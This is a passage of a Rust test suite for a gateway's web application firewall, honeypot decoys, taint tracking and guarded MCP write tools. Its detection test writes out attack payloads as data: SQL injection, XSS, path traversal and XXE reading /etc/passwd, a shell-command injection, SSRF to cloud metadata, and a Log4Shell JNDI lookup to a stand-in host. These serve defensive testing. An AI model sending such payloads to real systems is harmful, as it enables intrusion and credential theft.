//! Comprehensive tests & property invariants for built-in Fast-Path WAF, active deception/honeypot,
//! dual-scope TTL taint table, independent `SecurityPolicy` CRD, Rollout/SLO exemption,
//! L7 -> eBPF/XDP ban handoff, RGL `sec.*` APIs, and guarded CLI/MCP write workflows.

use super::agent_gateway_invariants::{
    TestProxy, dyn_obj, http_reply, k8s_add_service, k8s_gateway_base, k8s_options, mk_backend,
    plain_listener, spawn_http_responder,
};
use crate::{
    defense::{
        CompiledDefense, DefenseAction, DefenseMode, DefensePolicy, DefenseVerdict,
        cli::{self, CorpusSample, PatchOp, WriteGuard},
        deception::{BackendObjectRef, DecoyAction, DecoySpec, TarpitBudget},
        rules::{ALL_RULESETS, CustomRuleSpec, ExclusionSpec, Severity},
        taint::{TaintLevel, TaintScope, TaintTable},
    },
    gateway::{
        build::{self, History},
        controller::{Options, Resources},
        security_policy::SECURITY_POLICY_KIND,
    },
    runtime::Shared,
    script::{Compiler, RequestData, RequestHeaders, agent},
};
use serde_json::{Value, json};
use std::{
    collections::BTreeMap,
    net::IpAddr,
    sync::Arc,
    time::{Duration, Instant},
};

fn full_owasp_policy(mode: DefenseMode) -> DefensePolicy {
    let mut policy = DefensePolicy {
        mode,
        ..Default::default()
    };
    policy.waf.rulesets = ALL_RULESETS.iter().map(|s| (*s).to_owned()).collect();
    policy.waf.thresholds.forensic_mirror = 5;
    policy.waf.thresholds.honeypot = 10;
    policy.waf.thresholds.block = 20;
    policy.taint.scope = TaintScope::Gateway;
    policy.taint.trap_score = 10;
    policy.taint.ban_score = 25;
    policy.deception.honeypot_backend = Some("honeypot:8080".into());
    policy.deception.decoys.push(DecoySpec {
        name: "dot-env".into(),
        match_paths: vec!["/.env".into(), "/.git/config".into()],
        action: DecoyAction::DecoyAndTaint,
        taint_points: 15,
        status: 200,
        headers: BTreeMap::from([
            ("Content-Type".into(), "text/plain; charset=utf-8".into()),
            ("Server".into(), "Apache/2.4.49".into()),
        ]),
        body: "APP_ENV=production\nAWS_ACCESS_KEY_ID=AKIA_CANARY_001\n".into(),
        canary_cookie: Some("rgnix_canary".into()),
        ..Default::default()
    });
    policy
}

fn make_req(
    client: &str,
    method: &str,
    path: &str,
    query: &str,
    headers: BTreeMap<String, String>,
    body: Option<&str>,
) -> RequestData {
    RequestData {
        method: method.into(),
        path: path.into(),
        query: query.into(),
        host: "api.example.test".into(),
        remote_addr: client.into(),
        scheme: "https".into(),
        headers: RequestHeaders::from(headers),
        body: body.map(|b| crate::body::BodyView {
            bytes: bytes::Bytes::copy_from_slice(b.as_bytes()),
            complete: true,
        }),
        ..Default::default()
    }
}

fn eval_once(compiled: &CompiledDefense, req: &RequestData) -> DefenseVerdict {
    crate::defense::evaluate(
        compiled,
        "r1",
        req,
        None,
        &TaintTable::new(64),
        Instant::now(),
    )
}

fn mcp_call(guard: &WriteGuard, id: u64, name: &str, arguments: Value) -> Value {
    agent::handle_mcp_message_with_guard(
        &json!({
            "jsonrpc": "2.0", "id": id, "method": "tools/call",
            "params": { "name": name, "arguments": arguments }
        }),
        guard,
    )
    .unwrap()
}

fn mcp_text(reply: &Value) -> &str {
    reply["result"]["content"][0]["text"].as_str().unwrap()
}

fn mcp_json(reply: &Value) -> Value {
    serde_json::from_str(mcp_text(reply)).unwrap()
}

fn req_get(ip: &str, path: &str, query: &str) -> RequestData {
    make_req_raw(ip, "GET", path, query, &[], None)
}

fn req_post(ip: &str, path: &str, ct: &str, body: &[u8]) -> RequestData {
    make_req_raw(ip, "POST", path, "", &[("content-type", ct)], Some(body))
}

#[test]
fn owasp_top10_detection_and_zero_false_positives() {
    let mut policy = full_owasp_policy(DefenseMode::Enforce);
    policy.waf.exclusions.push(ExclusionSpec {
        path_prefix: Some("/api/v1/posts".into()),
        target: Some("json:/body_html".into()),
        rulesets: vec!["xss".into()],
        rule_ids: vec![],
        skip_body: false,
        expires_at: None,
    });
    let compiled = policy.compile(Some("honeypot:8080".into()), None).unwrap();

    // 1. All 8 OWASP categories (including anti-evasion variants) must be detected.
    let attacks: Vec<(&str, RequestData, &str)> = vec![
        (
            "sqli-tautology",
            req_get("203.0.113.1", "/api/users", "id=1'+OR+'1'='1"),
            "sqli",
        ),
        (
            "sqli-comment-evasion",
            req_get(
                "203.0.113.2",
                "/api/users",
                "id=1/**/UN/**/ION/**/SE/**/LECT/**/username,password/**/FROM/**/users--",
            ),
            "sqli",
        ),
        (
            "xss-script",
            req_post(
                "203.0.113.3",
                "/api/comments",
                "application/json",
                br#"{"text":"hello <script>alert(1)</script>"}"#,
            ),
            "xss",
        ),
        (
            "xss-html-entity-evasion",
            req_get(
                "203.0.113.4",
                "/search",
                "q=%26lt%3Bimg+src%3Dx+onerror%3Dalert(1)%26gt%3B",
            ),
            "xss",
        ),
        (
            "lfi-double-encoded",
            req_get(
                "203.0.113.5",
                "/download",
                "file=%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            ),
            "path-traversal",
        ),
        (
            "rce-shell-chain",
            req_post(
                "203.0.113.6",
                "/api/ping",
                "application/json",
                br#"{"host":"8.8.8.8; /bin/sh -c whoami"}"#,
            ),
            "rce",
        ),
        (
            "ssrf-aws-imds",
            req_post(
                "203.0.113.7",
                "/api/webhook",
                "application/json",
                br#"{"url":"http://169.254.169.254/latest/meta-data/iam/"}"#,
            ),
            "ssrf",
        ),
        (
            "java-log4shell",
            make_req_raw(
                "203.0.113.8",
                "GET",
                "/api/login",
                "",
                &[("user-agent", "${jndi:ldap://evil.test/a}")],
                None,
            ),
            "java-rce",
        ),
        (
            "xxe-entity",
            req_post(
                "203.0.113.9",
                "/api/xml",
                "application/xml",
                br#"<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>"#,
            ),
            "xxe-ssti",
        ),
        (
            "ssti-jinja",
            req_get(
                "203.0.113.10",
                "/greet",
                "name={{''.__class__.__mro__[1].__subclasses__()}}",
            ),
            "xxe-ssti",
        ),
        (
            "scanner-sqlmap",
            make_req_raw(
                "203.0.113.11",
                "GET",
                "/api/health",
                "",
                &[("user-agent", "sqlmap/1.8#stable")],
                None,
            ),
            "scanner",
        ),
    ];

    for (label, req, expected_tag) in attacks {
        let v = eval_once(&compiled, &req);
        assert!(
            v.tags.contains(expected_tag),
            "attack {label} missed expected tag {expected_tag}; got tags={:?}, hits={:?}",
            v.tags,
            v.hits
        );
        assert_ne!(
            v.effective_action,
            DefenseAction::Allow,
            "attack {label} was unexpectedly allowed"
        );
    }

    // 2. Normal traffic corpus (including excluded rich-text HTML field) must have 0 false positives.
    let benign = [
        make_req_raw("198.51.100.1", "GET", "/api/v1/orders", "page=2&limit=50&sort=created_at", &[("user-agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X)")], None),
        req_post("198.51.100.2", "/api/v1/notes", "application/json", br#"{"author":"O'Reilly","note":"Please select an item and update the order quantity to 3"}"#),
        req_post("198.51.100.3", "/api/v1/cn", "application/json", " {\"title\":\"2026年网关性能测试报告\",\"summary\":\"吞吐量提升 30%，支持高并发查询\"}".as_bytes()),
        // Excluded rich-text field should not trigger XSS false positive.
        req_post("198.51.100.4", "/api/v1/posts", "application/json", br#"{"title":"My Post","body_html":"<img src=\"x\" onerror=\"demo()\">"}"#),
    ];

    for (i, req) in benign.iter().enumerate() {
        let v = eval_once(&compiled, req);
        assert_eq!(
            v.effective_action,
            DefenseAction::Allow,
            "benign request #{i} triggered false positive: score={}, hits={:?}",
            v.effective_score,
            v.hits
        );
    }
}

#[test]
fn redos_adversarial_64k_payloads_stay_strictly_linear_time() {
    let policy = full_owasp_policy(DefenseMode::Enforce);
    let compiled = policy.compile(Some("honeypot:8080".into()), None).unwrap();
    let taint = TaintTable::new(64);

    let adversarial = [
        format!("'{}", "a".repeat(64 * 1024)),
        format!("{}{}", "(".repeat(16 * 1024), ")".repeat(16 * 1024)),
        "%25".repeat(20 * 1024),
        format!("{{{{{}", "a".repeat(60 * 1024)),
        "/*comment*/".repeat(5000),
    ];

    for (idx, payload) in adversarial.iter().enumerate() {
        let req = make_req(
            "203.0.113.99",
            "POST",
            "/api/submit",
            "",
            BTreeMap::from([("content-type".into(), "text/plain".into())]),
            Some(payload),
        );
        let started = Instant::now();
        let _ = crate::defense::evaluate(&compiled, "redos-route", &req, None, &taint, started);
        let elapsed = started.elapsed();
        assert!(
            elapsed < Duration::from_millis(50),
            "adversarial payload #{idx} took {:?}, violating linear-time bound",
            elapsed
        );
    }
}

#[test]
fn dual_scope_taint_gateway_shared_vs_route_isolated_and_decoy_trap() {
    let taint = TaintTable::new(256);
    let now = Instant::now();

    // Gateway-scoped routes A and B share taint.
    let gw_policy = full_owasp_policy(DefenseMode::Enforce);
    let compiled_gw = gw_policy
        .compile(Some("honeypot:8080".into()), None)
        .unwrap();

    // Attacker probes `/.env` on Route A.
    let probe = make_req("203.0.113.77", "GET", "/.env", "", BTreeMap::new(), None);
    let v1 = crate::defense::evaluate(&compiled_gw, "route-a", &probe, None, &taint, now);
    assert_eq!(v1.effective_action, DefenseAction::Decoy);
    assert_eq!(v1.decoy_name.as_deref(), Some("dot-env"));
    assert_eq!(v1.taint_level, TaintLevel::Trapped);
    assert!(
        v1.decoy_reply
            .as_ref()
            .unwrap()
            .headers
            .iter()
            .any(|(k, v, _)| k == "set-cookie" && v.contains("rgnix_canary=cnry_"))
    );

    // Same attacker sends a completely clean request to Route B -> automatically diverted to Honeypot!
    let clean_b = make_req(
        "203.0.113.77",
        "GET",
        "/api/v1/account",
        "",
        BTreeMap::new(),
        None,
    );
    let v2 = crate::defense::evaluate(&compiled_gw, "route-b", &clean_b, None, &taint, now);
    assert!(v2.was_trapped);
    assert_eq!(v2.effective_action, DefenseAction::Honeypot);

    // Route-isolated policy on Route C (inheritGatewayTaint=false) does NOT trap 203.0.113.77.
    let mut iso_policy = full_owasp_policy(DefenseMode::Enforce);
    iso_policy.taint.scope = TaintScope::Route;
    iso_policy.taint.inherit_gateway_taint = false;
    let compiled_iso = iso_policy
        .compile(Some("honeypot:8080".into()), None)
        .unwrap();

    let v3 = crate::defense::evaluate(&compiled_iso, "route-c", &clean_b, None, &taint, now);
    assert!(!v3.was_trapped);
    assert_eq!(v3.effective_action, DefenseAction::Allow);

    // Different attacker hits decoy on isolated Route C -> trapped on Route C ONLY, NOT Route A!
    let probe_c = make_req("198.51.100.88", "GET", "/.env", "", BTreeMap::new(), None);
    let v4 = crate::defense::evaluate(&compiled_iso, "route-c", &probe_c, None, &taint, now);
    assert_eq!(v4.effective_action, DefenseAction::Decoy);
    let clean_c_same_ip = make_req(
        "198.51.100.88",
        "GET",
        "/api/items",
        "",
        BTreeMap::new(),
        None,
    );
    let v5 = crate::defense::evaluate(
        &compiled_iso,
        "route-c",
        &clean_c_same_ip,
        None,
        &taint,
        now,
    );
    assert_eq!(v5.effective_action, DefenseAction::Honeypot);
    let v6 = crate::defense::evaluate(&compiled_gw, "route-a", &clean_c_same_ip, None, &taint, now);
    assert_eq!(v6.effective_action, DefenseAction::Allow);
}

#[test]
fn tarpit_budget_enforces_per_ip_and_global_caps_cleanly() {
    let budget = TarpitBudget::new(3);
    let ip1: IpAddr = "203.0.113.10".parse().unwrap();
    let ip2: IpAddr = "203.0.113.11".parse().unwrap();

    let p1 = budget.try_acquire(ip1, 2).expect("first ip1");
    let p2 = budget.try_acquire(ip1, 2).expect("second ip1");
    // Per-IP cap of 2 blocks third ip1 attempt.
    assert!(budget.try_acquire(ip1, 2).is_none());
    // Different IP can still claim the 3rd global slot.
    let p3 = budget.try_acquire(ip2, 2).expect("first ip2");
    assert_eq!(budget.active_count(), 3);
    // Global cap of 3 now exhausted.
    assert!(budget.try_acquire(ip2, 2).is_none());

    drop(p1);
    drop(p2);
    drop(p3);
    assert_eq!(budget.active_count(), 0);
    assert!(budget.try_acquire(ip1, 2).is_some());
}

#[tokio::test]
async fn xdp_ban_handoff_receives_ban_only_in_enforce_gateway_scope() {
    let dir = tempfile::tempdir().unwrap();
    let sock_path = dir.path().join("xdp-ban.sock");
    let listener = tokio::net::UnixListener::bind(&sock_path).unwrap();

    let (received_tx, received_rx) = tokio::sync::oneshot::channel::<String>();
    tokio::spawn(async move {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        if let Ok((mut stream, _)) = listener.accept().await {
            let mut buf = vec![0u8; 2048];
            let n = stream.read(&mut buf).await.unwrap_or(0);
            let _ = stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}")
                .await;
            let _ = received_tx.send(String::from_utf8_lossy(&buf[..n]).into_owned());
        }
    });

    let (ban_client, rx, path) = crate::xdp::handoff::BanClient::spawn(Some(sock_path));
    tokio::spawn(crate::xdp::handoff::BanClient::run_dispatcher(
        path.unwrap(),
        rx.unwrap(),
    ));

    let mut policy = full_owasp_policy(DefenseMode::Observe);
    policy.taint.xdp_ban.enabled = true;
    policy.taint.ban_score = 10;
    let compiled_obs = policy.compile(None, None).unwrap();
    let taint = TaintTable::new(64);

    // Observe mode must NEVER emit an XDP ban.
    let sqli_req = make_req(
        "203.0.113.55",
        "GET",
        "/api/users",
        "id=1'+UNION+SELECT+1,2,3--",
        BTreeMap::new(),
        None,
    );
    let v_obs =
        crate::defense::evaluate(&compiled_obs, "r1", &sqli_req, None, &taint, Instant::now());
    assert!(!v_obs.should_emit_xdp_ban);
    assert_eq!(v_obs.effective_action, DefenseAction::Observe);

    // Enforce mode in Gateway scope DOES emit XDP ban.
    policy.mode = DefenseMode::Enforce;
    let compiled_enf = policy.compile(None, None).unwrap();
    let v_enf =
        crate::defense::evaluate(&compiled_enf, "r1", &sqli_req, None, &taint, Instant::now());
    assert!(v_enf.should_emit_xdp_ban);
    ban_client.ban_ip(
        "203.0.113.55".parse().unwrap(),
        compiled_enf.xdp_ban_ttl.as_secs(),
        v_enf.xdp_ban_reason.as_deref().unwrap(),
    );

    let payload = tokio::time::timeout(Duration::from_secs(2), received_rx)
        .await
        .expect("xdp ban arrived in time")
        .unwrap();
    assert!(payload.contains("POST /v1/bans"));
    assert!(payload.contains("203.0.113.55/32"));
}

fn security_gateway_fixture() -> (Options, Resources, Arc<Shared>) {
    let options = k8s_options("edge", "main", 80);
    let mut base_resources = k8s_gateway_base("edge", "main", 80);
    base_resources.insert(
        "HTTPRoute".into(),
        vec![dyn_obj(json!({
            "apiVersion": "gateway.networking.k8s.io/v1",
            "kind": "HTTPRoute",
            "metadata": {"name": "api", "namespace": "prod", "uid": "rt-1", "creationTimestamp": "2026-12-01T00:00:00Z"},
            "spec": {
                "parentRefs": [{"name": "main", "namespace": "edge"}],
                "hostnames": ["api.example.test"],
                "rules": [{"backendRefs": [{"name": "app", "port": 8080}]}]
            }
        }))],
    );
    k8s_add_service(
        &mut base_resources,
        "prod",
        "app",
        "svc-app",
        8080,
        8080,
        "10.1.0.10",
    );
    k8s_add_service(
        &mut base_resources,
        "sec-honeypot",
        "web-honeypot",
        "svc-hp",
        8080,
        8080,
        "10.99.0.5",
    );

    let shared = Shared::for_test(crate::model::RuntimeSnapshot::empty(vec![plain_listener(
        "0.0.0.0:8080".parse().unwrap(),
    )]));
    (options, base_resources, shared)
}

#[test]
fn security_policy_unresolved_backends_reject_preview_status_and_wait() {
    let (options, base, shared) = security_gateway_fixture();
    for (ns, kind, target, mut spec) in [
        (
            "edge",
            "Gateway",
            "main",
            json!({
                "deception": {"honeypotBackendRef": {"namespace":"edge", "name":"missing", "port":8080}}
            }),
        ),
        (
            "edge",
            "Gateway",
            "main",
            json!({
                "deception": {"honeypotBackend":"unbound"}
            }),
        ),
        (
            "prod",
            "HTTPRoute",
            "api",
            json!({
                "forensic": {"mirrorBackendRef": {"name":"app", "port":8081}}
            }),
        ),
    ] {
        spec["targetRefs"] = json!([{"kind":kind, "name":target}]);
        spec["mode"] = json!("observe");
        let candidate = dyn_obj(json!({
            "apiVersion":"rgnix.io/v1beta1","kind":"SecurityPolicy",
            "metadata":{"name":"defense","namespace":ns,"generation":2},"spec":spec
        }));
        let mut res = base.clone();
        if spec["deception"]["honeypotBackend"].is_string() {
            // The binding fails on the route but the bad alias came from its Gateway.
            res.push(
                SECURITY_POLICY_KIND,
                dyn_obj(json!({
                    "apiVersion":"rgnix.io/v1beta1","kind":"SecurityPolicy",
                    "metadata":{"name":"child","namespace":"prod"},
                    "spec":{"targetRefs":[{"kind":"HTTPRoute","name":"api"}],"mode":"observe"}
                })),
            );
        }
        *shared.gateway_preview.lock().unwrap() = Some(crate::gateway::PreviewInput::for_test(
            options.clone(),
            res.clone(),
        ));
        let preview = crate::gateway::validate(&shared, (*candidate).clone()).unwrap();
        assert_eq!(preview["valid"], false, "{spec}: {preview}");
        assert!(
            preview["errors"]
                .as_array()
                .unwrap()
                .iter()
                .any(|e| e["condition"] == "Accepted" && e["reason"] == "Invalid"),
            "{preview}"
        );
        res.upsert(SECURITY_POLICY_KIND, candidate.clone());
        let (built, _) = build::build(&res, &options, &shared, History::default());
        let status = &built
            .updates
            .iter()
            .find(|u| {
                u.kind == SECURITY_POLICY_KIND
                    && u.object.metadata.name.as_deref() == Some("defense")
            })
            .unwrap()
            .status;
        let conditions = status["ancestors"][0]["conditions"].as_array().unwrap();
        for ty in ["Accepted", "Converged"] {
            assert!(
                conditions
                    .iter()
                    .any(|c| c["type"] == ty && c["status"] == "False"),
                "{status}"
            );
        }
        assert_eq!(status["readyReplicas"], 0);
        let route = built
            .updates
            .iter()
            .find(|u| u.kind == "HTTPRoute")
            .unwrap();
        assert!(
            route.status["parents"][0]["conditions"]
                .as_array()
                .unwrap()
                .iter()
                .any(|c| c["reason"] == "InvalidSecurityPolicy" && c["status"] == "False")
        );
        let mut observed = (*candidate).clone();
        observed.data["status"] = status.clone();
        assert!(
            cli::converged_k8s_policy(&observed, cli::ExpectedDigest::Declared("pending"), 1)
                .is_err()
        );
        observed.metadata.generation = Some(3);
        assert!(
            cli::converged_k8s_policy(&observed, cli::ExpectedDigest::Declared("pending"), 1)
                .unwrap()
                .is_none()
        );
    }
}

#[test]
fn security_policy_wait_matches_current_declaration_and_effective_digest() {
    let (options, mut res, shared) = security_gateway_fixture();
    res.push(
        "ConfigMap",
        dyn_obj(json!({
            "apiVersion":"v1","kind":"ConfigMap","metadata":{"name":"pages","namespace":"prod"},
            "data":{"body":"from configmap"}
        })),
    );
    let candidate = dyn_obj(json!({
        "apiVersion":"rgnix.io/v1beta1","kind":"SecurityPolicy",
        "metadata":{"name":"route-defense","namespace":"prod","generation":4},
        "spec":{
            "targetRefs":[{"kind":"HTTPRoute","name":"api"}],"mode":"observe",
            "deception":{
                "honeypotBackendRef":{"name":"app","port":8080},
                "decoys":[{"name":"template","matchPaths":["/template"],"bodyConfigMapRef":{"name":"pages","key":"body"}}]
            }
        }
    }));
    res.push(SECURITY_POLICY_KIND, candidate.clone());
    let (mut built, _) = build::build(&res, &options, &shared, History::default());
    crate::gateway::status::record_publication(&mut built.updates, 1);
    let defense = built.snapshot.hosts[0].routes[0]
        .settings
        .defense
        .as_ref()
        .unwrap();
    assert_eq!(defense.effective_decoys[0].body, "from configmap");
    assert_eq!(
        defense.honeypot_backend_key.as_deref(),
        Some("defense:prod/app:8080")
    );
    let status = &built
        .updates
        .iter()
        .find(|u| u.kind == SECURITY_POLICY_KIND)
        .unwrap()
        .status;
    let spec: crate::gateway::security_policy::Spec =
        serde_json::from_value(candidate.data["spec"].clone()).unwrap();
    let declared = spec.to_defense_policy().digest().unwrap();
    assert_ne!(declared, defense.digest);
    assert_eq!(status["observedDeclaredDigest"], declared);
    assert_eq!(status["observedDefenseDigest"], defense.digest);
    let mut observed = (*candidate).clone();
    observed.data["status"] = status.clone();
    assert!(
        cli::converged_k8s_policy(&observed, cli::ExpectedDigest::Declared(&defense.digest), 1)
            .unwrap()
            .is_none()
    );
    for sha in [
        cli::ExpectedDigest::Declared(&declared),
        cli::ExpectedDigest::DeclaredOrEffective(&defense.digest),
    ] {
        let result = cli::converged_k8s_policy(&observed, sha, 1)
            .unwrap()
            .unwrap();
        assert_eq!(result["observed_defense_digest"], defense.digest);
        assert!(
            cli::converged_k8s_policy(&observed, sha, 2)
                .unwrap()
                .is_none()
        );
    }
    observed.data["status"]
        .as_object_mut()
        .unwrap()
        .remove("observedDeclaredDigest");
    assert!(
        cli::converged_k8s_policy(&observed, cli::ExpectedDigest::Declared(&declared), 1)
            .unwrap()
            .is_some()
    );
    observed.metadata.generation = Some(5);
    assert!(
        cli::converged_k8s_policy(&observed, cli::ExpectedDigest::Declared(&declared), 1)
            .unwrap()
            .is_none()
    );
}

#[test]
fn security_policy_gateway_rules_share_templates_and_keep_independent_limits() {
    let (options, mut res, shared) = security_gateway_fixture();
    let mut route = (**res.find("HTTPRoute", "prod", "api").unwrap()).clone();
    route.data["spec"]["rules"] = json!([
        {"matches":[{"path":{"type":"PathPrefix","value":"/a"}}],"backendRefs":[{"name":"app","port":8080}]},
        {"matches":[{"path":{"type":"PathPrefix","value":"/b"}}],"backendRefs":[{"name":"app","port":8080}]}
    ]);
    res.upsert("HTTPRoute", Arc::new(route));
    res.push(SECURITY_POLICY_KIND, dyn_obj(json!({
        "apiVersion":"rgnix.io/v1beta1","kind":"SecurityPolicy",
        "metadata":{"name":"gateway-defense","namespace":"edge"},
        "spec":{
            "targetRefs":[{"kind":"Gateway","name":"main"}],"mode":"observe",
            "forensic":{"maxEventsPerSecond":1},
            "deception":{"decoys":[{"name":"page","matchPaths":["/page"],"body":"x".repeat(65536)}]}
        }
    })));
    let (built, _) = build::build(&res, &options, &shared, History::default());
    let entries = &built.snapshot.gateway.as_ref().unwrap().listeners[0].entries;
    let a = entries[0].route.settings.defense.as_ref().unwrap();
    let b = entries[1].route.settings.defense.as_ref().unwrap();
    assert!(std::ptr::eq(&a.policy, &b.policy));
    assert!(std::ptr::eq(&a.effective_decoys[0], &b.effective_decoys[0]));
    assert!(a.forensic_limiter.allow(1));
    assert!(!a.forensic_limiter.allow(1));
    assert!(b.forensic_limiter.allow(1));
}

#[test]
fn independent_security_policy_crd_gateway_lock_and_reference_grant() {
    let (options, base_resources, shared) = security_gateway_fixture();

    // Case 1: Cross-namespace honeypotBackendRef WITHOUT ReferenceGrant -> RefNotPermitted & fail-closed.
    let mut res_no_grant = base_resources.clone();
    res_no_grant.insert(
        SECURITY_POLICY_KIND.into(),
        vec![dyn_obj(json!({
            "apiVersion": "rgnix.io/v1beta1",
            "kind": "SecurityPolicy",
            "metadata": {"name": "gw-sec", "namespace": "edge", "uid": "sp-1", "creationTimestamp": "2026-12-01T00:00:00Z"},
            "spec": {
                "targetRefs": [{"kind": "Gateway", "name": "main"}],
                "mode": "enforce",
                "locked": true,
                "waf": {"rulesets": ["sqli", "xss"]},
                "deception": {
                    "honeypotBackendRef": {"name": "web-honeypot", "namespace": "sec-honeypot", "port": 8080}
                }
            }
        }))],
    );
    let (built_no_grant, _) = build::build(&res_no_grant, &options, &shared, History::default());
    let sp_status = built_no_grant
        .updates
        .iter()
        .find(|u| u.kind == SECURITY_POLICY_KIND)
        .expect("SecurityPolicy status update");
    assert_eq!(
        sp_status.status["ancestors"][0]["conditions"][0]["reason"],
        "RefNotPermitted"
    );

    // Case 2: Add ReferenceGrant from rgnix.io/SecurityPolicy -> accepted!
    // Also add a Route SecurityPolicy trying to downgrade locked mode to `observe` -> PolicyLocked!
    let mut res_locked = res_no_grant.clone();
    res_locked.insert(
        "ReferenceGrant".into(),
        vec![dyn_obj(json!({
            "apiVersion": "gateway.networking.k8s.io/v1beta1",
            "kind": "ReferenceGrant",
            "metadata": {"name": "allow-secpol", "namespace": "sec-honeypot"},
            "spec": {
                "from": [{"group": "rgnix.io", "kind": "SecurityPolicy", "namespace": "edge"}],
                "to": [{"group": "", "kind": "Service", "name": "web-honeypot"}]
            }
        }))],
    );
    res_locked.upsert(
        SECURITY_POLICY_KIND,
        dyn_obj(json!({
            "apiVersion": "rgnix.io/v1beta1",
            "kind": "SecurityPolicy",
            "metadata": {"name": "route-downgrade", "namespace": "prod", "uid": "sp-2", "creationTimestamp": "2026-12-02T00:00:00Z"},
            "spec": {
                "targetRefs": [{"kind": "HTTPRoute", "name": "api"}],
                "mode": "observe"
            }
        })),
    );
    let (built_locked, _) = build::build(&res_locked, &options, &shared, History::default());
    let gw_sp = built_locked
        .updates
        .iter()
        .find(|u| {
            u.kind == SECURITY_POLICY_KIND && u.object.metadata.name.as_deref() == Some("gw-sec")
        })
        .unwrap();
    assert_eq!(
        gw_sp.status["ancestors"][0]["conditions"][0]["status"],
        "True"
    );
    assert!(gw_sp.status["observedDefenseDigest"].is_string());

    let rt_sp = built_locked
        .updates
        .iter()
        .find(|u| {
            u.kind == SECURITY_POLICY_KIND
                && u.object.metadata.name.as_deref() == Some("route-downgrade")
        })
        .unwrap();
    assert_eq!(
        rt_sp.status["ancestors"][0]["conditions"][0]["status"],
        "False"
    );
    assert_eq!(
        rt_sp.status["ancestors"][0]["conditions"][0]["reason"],
        "PolicyLocked"
    );

    // Case 3: Valid Route SecurityPolicy with single-route taint isolation + cross-ns Gateway honeypot inherited!
    let mut res_ok = res_locked.clone();
    res_ok.upsert(
        SECURITY_POLICY_KIND,
        dyn_obj(json!({
            "apiVersion": "rgnix.io/v1beta1",
            "kind": "SecurityPolicy",
            "metadata": {"name": "route-downgrade", "namespace": "prod", "uid": "sp-2", "creationTimestamp": "2026-12-02T00:00:00Z"},
            "spec": {
                "targetRefs": [{"kind": "HTTPRoute", "name": "api"}],
                "mode": "enforce",
                "taint": {"scope": "route", "inheritGatewayTaint": false}
            }
        })),
    );
    let (mut built_ok, _) = build::build(&res_ok, &options, &shared, History::default());
    crate::gateway::status::record_publication(&mut built_ok.updates, 1);
    assert!(
        built_ok
            .snapshot
            .backends
            .contains_key("defense:sec-honeypot/web-honeypot:8080")
    );
    let route = &built_ok.snapshot.hosts[0].routes[0];
    let def = route
        .settings
        .defense
        .as_ref()
        .expect("compiled defense attached to route");
    let child = built_ok
        .updates
        .iter()
        .find(|u| {
            u.kind == SECURITY_POLICY_KIND
                && u.object.metadata.name.as_deref() == Some("route-downgrade")
        })
        .unwrap();
    let mut observed = (*child.object).clone();
    observed.data["status"] = child.status.clone();
    let spec: crate::gateway::security_policy::Spec =
        serde_json::from_value(observed.data["spec"].clone()).unwrap();
    let declared = spec.to_defense_policy().digest().unwrap();
    assert_ne!(declared, def.digest);
    let result = cli::converged_k8s_policy(&observed, cli::ExpectedDigest::Declared(&declared), 1)
        .unwrap()
        .unwrap();
    assert_eq!(result["observed_defense_digest"], def.digest);
    assert_eq!(def.policy.mode, DefenseMode::Enforce);
    assert_eq!(def.policy.taint.scope, TaintScope::Route);
    assert!(def.enabled_rulesets.contains("sqli"));
    assert_eq!(
        def.honeypot_backend_key.as_deref(),
        Some("defense:sec-honeypot/web-honeypot:8080")
    );
}

#[test]
fn mcp_and_cli_defense_write_guardrails_cas_patch_and_rollback() {
    // 1. Default MCP (read-only) must NOT advertise write tools and must reject write calls.
    let list_ro =
        agent::handle_mcp_message(&json!({"jsonrpc": "2.0", "id": 1, "method": "tools/list"}))
            .unwrap();
    let names_ro: Vec<&str> = list_ro["result"]["tools"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert!(names_ro.contains(&"rgnix_defense_inspect"));
    assert!(names_ro.contains(&"rgnix_defense_verify"));
    assert!(names_ro.contains(&"rgnix_defense_wait"));
    assert!(names_ro.contains(&"rgnix_defense_taint_list"));
    assert!(names_ro.contains(&"rgnix_defense_events"));
    assert!(!names_ro.contains(&"rgnix_defense_apply"));
    assert!(!names_ro.contains(&"rgnix_defense_patch"));
    assert!(!names_ro.contains(&"rgnix_defense_rollback"));
    assert!(!names_ro.contains(&"rgnix_defense_taint_clear"));

    let call_ro = mcp_call(
        &WriteGuard::default(),
        2,
        "rgnix_defense_apply",
        json!({"target_file": "/tmp/evil.json", "spec": {}, "reason": "test"}),
    );
    assert_eq!(call_ro["result"]["isError"], true);
    assert!(mcp_text(&call_ro).contains("DEFENSE_WRITE_DISABLED"));

    // 2. Opt-in MCP write guard with strict file allowlist & history dir.
    let dir = tempfile::tempdir().unwrap();
    let allowed_file = dir.path().join("defense.json");
    let forbidden_file = dir.path().join("other.json");
    let hist_dir = dir.path().join("history");

    let guard = WriteGuard {
        enabled: true,
        enforce_namespace_allowlist: true,
        allowed_namespaces: vec!["prod".into()],
        allow_gateway_policy: false,
        allow_downgrade: false,
        enforce_file_allowlist: true,
        allowed_files: vec![allowed_file.clone()],
        history_dir: Some(hist_dir.clone()),
        ..Default::default()
    };

    let list_rw = agent::handle_mcp_message_with_guard(
        &json!({"jsonrpc": "2.0", "id": 3, "method": "tools/list"}),
        &guard,
    )
    .unwrap();
    let names_rw: Vec<&str> = list_rw["result"]["tools"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert!(names_rw.contains(&"rgnix_defense_apply"));
    assert!(names_rw.contains(&"rgnix_defense_patch"));
    assert!(names_rw.contains(&"rgnix_defense_rollback"));
    assert!(names_rw.contains(&"rgnix_defense_taint_clear"));

    // Writing outside allowlist must fail.
    let err_outside = mcp_call(
        &guard,
        4,
        "rgnix_defense_apply",
        json!({
            "target_file": forbidden_file.to_str().unwrap(),
            "spec": full_owasp_policy(DefenseMode::Enforce),
            "reason": "test-outside"
        }),
    );
    assert_eq!(err_outside["result"]["isError"], true);
    assert!(mcp_text(&err_outside).contains("DEFENSE_FILE_FORBIDDEN"));

    // Dry-run apply to allowed file leaves file uncreated.
    let dry = mcp_call(
        &guard,
        5,
        "rgnix_defense_apply",
        json!({
            "target_file": allowed_file.to_str().unwrap(),
